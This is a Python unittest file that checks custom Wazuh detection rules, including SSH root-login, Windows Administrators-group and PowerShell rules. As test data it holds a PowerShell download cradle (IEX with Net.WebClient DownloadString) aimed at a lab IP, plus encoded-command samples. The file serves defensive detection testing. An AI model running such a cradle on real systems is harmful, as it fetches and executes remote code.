"""Offline checks for wazuh/local_rules.xml (standard library only, no Wazuh server needed).

Run:  python -m unittest discover tests -v

These tests check the XML, the rule IDs and the regular expressions. They do not replace
wazuh-logtest, which also tests decoding and correlation on a real Wazuh server.
"""
import base64
import re
import unittest
import xml.etree.ElementTree as ET
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
XML = (ROOT / "wazuh" / "local_rules.xml").read_text(encoding="utf-8")
# A Wazuh rules file has several top-level <group> elements, so wrap it in one root.
RULES = {r.get("id"): r for r in ET.fromstring(f"<root>{XML}</root>").iter("rule")}


def matches(rule_id, event):
    """True if every <field> regex of the rule matches the event."""
    return all(re.search(f.text, event.get(f.get("name"), "")) for f in RULES[rule_id].findall("field"))


def process(command_line, image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"):
    return {"win.eventdata.image": image, "win.eventdata.commandLine": command_line}


class RuleFile(unittest.TestCase):
    def test_ids_are_unique_and_in_the_custom_range(self):
        ids = re.findall(r'<rule id="(\d+)"', XML)
        self.assertEqual(len(ids), len(set(ids)))
        self.assertTrue(all(100000 <= int(i) <= 120000 for i in ids))

    def test_every_rule_has_level_and_description(self):
        for rule_id, rule in RULES.items():
            with self.subTest(rule=rule_id):
                self.assertIn(int(rule.get("level")), range(0, 16))
                self.assertTrue(rule.findtext("description"))

    def test_parent_rules_exist(self):
        for rule in RULES.values():
            for tag in ("if_sid", "if_matched_sid"):
                parent = rule.findtext(tag)
                if parent and int(parent) >= 100000:      # lower IDs are built-in Wazuh rules
                    self.assertIn(parent, RULES)

    def test_root_login_rule_only_follows_sshd(self):
        # Regression: with if_group authentication_success it also fired on every sudo command.
        self.assertEqual(RULES["100210"].findtext("if_sid"), "5715")
        self.assertIsNone(RULES["100210"].find("if_group"))

    def test_readme_lists_the_custom_rules(self):
        readme = (ROOT / "README.md").read_text(encoding="utf-8")
        for rule_id in RULES:
            if not "100100" <= rule_id <= "100104":      # listed as a range
                self.assertIn(rule_id, readme)


class WindowsAccounts(unittest.TestCase):
    def test_only_the_administrators_group_matches(self):
        event = {"win.system.eventID": "4732", "win.eventdata.targetSid": "S-1-5-32-544"}
        self.assertTrue(matches("100301", event))
        self.assertFalse(matches("100301", {**event, "win.eventdata.targetSid": "S-1-5-32-545"}))


class PowerShell(unittest.TestCase):
    def test_encoded_command(self):
        b64 = base64.b64encode("Write-Output 'SOC lab test'".encode("utf-16-le")).decode()
        for flag in ("-e", "-ec", "-enc", "-EncodedCommand"):
            with self.subTest(flag=flag):
                self.assertTrue(matches("100400", process(f"powershell.exe -NoProfile {flag} {b64}")))

    def test_normal_commands_do_not_match(self):
        for cmd in ("powershell.exe -ExecutionPolicy Bypass -File backup.ps1",
                    "powershell.exe -NoProfile -Command Get-Process"):
            with self.subTest(cmd=cmd):
                self.assertFalse(matches("100400", process(cmd)))
                self.assertFalse(matches("100401", process(cmd)))

    def test_download_cradle(self):
        cradle = "IEX (New-Object Net.WebClient).DownloadString('http://192.168.56.40:8080/test.ps1')"
        self.assertTrue(matches("100401", process(f"powershell -Command {cradle}")))
        self.assertFalse(matches("100401", process("powershell Invoke-WebRequest http://example.com -OutFile a.zip")))


if __name__ == "__main__":
    unittest.main()
